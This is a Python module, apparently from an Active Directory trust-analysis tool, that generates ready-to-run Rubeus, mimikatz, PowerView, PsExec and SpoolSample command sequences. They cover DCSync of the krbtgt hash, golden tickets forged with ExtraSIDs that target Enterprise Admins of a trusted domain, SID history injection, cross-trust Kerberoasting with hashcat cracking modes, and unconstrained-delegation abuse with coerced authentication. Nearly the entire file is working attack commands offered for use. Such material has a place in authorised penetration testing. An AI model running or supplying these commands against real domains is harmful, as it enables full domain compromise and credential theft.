"""Rubeus command templates for Windows toolset."""

from __future__ import annotations

from typing import TYPE_CHECKING

if TYPE_CHECKING:
    from trustcrawler.analyser.models import Trust


def extrasids_golden(trust: Trust) -> list[dict]:
    """ExtraSIDs golden ticket via Rubeus."""
    source = trust.source_domain.lower()
    target = trust.target_domain.lower()
    target_sid = trust.target_sid or "S-1-5-21-<TARGET-SID>"

    return [
        {
            "step": 1,
            "title": f"DCSync KRBTGT hash from {source}",
            "prereq": f"Domain Admin on {source}",
            "command": (
                f"# From a DA context on {source}:\n"
                f"Rubeus.exe dump /service:krbtgt /nowrap"
            ),
            "notes": [
                "Or use mimikatz: lsadump::dcsync /domain:{} /user:krbtgt".format(source),
            ],
        },
        {
            "step": 2,
            "title": "Forge golden ticket with ExtraSIDs",
            "command": (
                f"Rubeus.exe golden /rc4:<KRBTGT_HASH>"
                f" /domain:{source}"
                f" /sid:<{source.upper()}-SID>"
                f" /sids:{target_sid}-519"
                f" /user:Administrator /ptt"
            ),
            "notes": [
                f"The /sids value targets Enterprise Admins of {target}.",
                "If AES is required: use /aes256:<AES_KEY> instead of /rc4.",
                "/ptt injects the ticket into the current session.",
            ],
        },
        {
            "step": 3,
            "title": "Access the target domain",
            "prereq": "Ticket injected via /ptt",
            "command": (
                f"# Verify access:\n"
                f"dir \\\\{target.split('.')[0]}-dc.{target}\\c$\n"
                f"\n"
                f"# Or get a shell:\n"
                f"PsExec.exe \\\\{target.split('.')[0]}-dc.{target} cmd.exe"
            ),
        },
    ]


def sid_history(trust: Trust) -> list[dict]:
    """SID history injection via Rubeus."""
    source = trust.source_domain.lower()
    target_sid = trust.target_sid or "S-1-5-21-<TARGET-SID>"

    return [
        {
            "step": 1,
            "title": "Forge ticket with SID history",
            "command": (
                f"Rubeus.exe golden /rc4:<KRBTGT_HASH>"
                f" /domain:{source}"
                f" /sid:<{source.upper()}-SID>"
                f" /sids:{target_sid}-519"
                f" /user:Administrator /ptt"
            ),
            "notes": [
                "Same technique as ExtraSIDs golden ticket.",
            ],
        },
    ]


def cross_kerberoast(trust: Trust) -> list[dict]:
    """Cross-trust Kerberoasting via Rubeus."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Kerberoast across trust to {target}",
            "command": (
                f"Rubeus.exe kerberoast /domain:{target} /nowrap"
            ),
            "notes": [
                "Rubeus will use the current user's TGT to get an inter-realm referral.",
                "Crack with hashcat -m 13100 (RC4) or -m 19700 (AES).",
            ],
        },
    ]


def foreign_membership(trust: Trust) -> list[dict]:
    """Foreign group membership enumeration via PowerView."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Enumerate foreign group members in {target}",
            "command": (
                f"# PowerView:\n"
                f"Get-DomainForeignGroupMember -Domain {target}\n"
                f"\n"
                f"# Or enumerate ForeignSecurityPrincipals directly:\n"
                f"Get-DomainObject -SearchBase 'CN=ForeignSecurityPrincipals,"
                f"DC={',DC='.join(target.split('.'))}' -Domain {target}"
            ),
        },
    ]


def tgt_delegation(trust: Trust) -> list[dict]:
    """TGT delegation abuse via Rubeus."""
    target = trust.target_domain.lower()

    return [
        {
            "step": 1,
            "title": f"Find unconstrained delegation in {target}",
            "command": (
                f"# PowerView:\n"
                f"Get-DomainComputer -Unconstrained -Domain {target}\n"
                f"\n"
                f"# Or ADModule:\n"
                f"Get-ADComputer -Filter {{TrustedForDelegation -eq $true}}"
                f" -Server {target}"
            ),
        },
        {
            "step": 2,
            "title": "Monitor for incoming TGTs",
            "prereq": "Control of an unconstrained delegation server",
            "command": (
                f"Rubeus.exe monitor /interval:5 /filteruser:DC$\n"
                f"\n"
                f"# Coerce auth from target DC:\n"
                f"SpoolSample.exe <TARGET-DC> <UNCONSTRAINED-SERVER>"
            ),
        },
    ]


RUBEUS_COMMANDS = {
    "extrasids_golden": extrasids_golden,
    "sid_history": sid_history,
    "cross_kerberoast": cross_kerberoast,
    "foreign_membership": foreign_membership,
    "tgt_delegation": tgt_delegation,
}
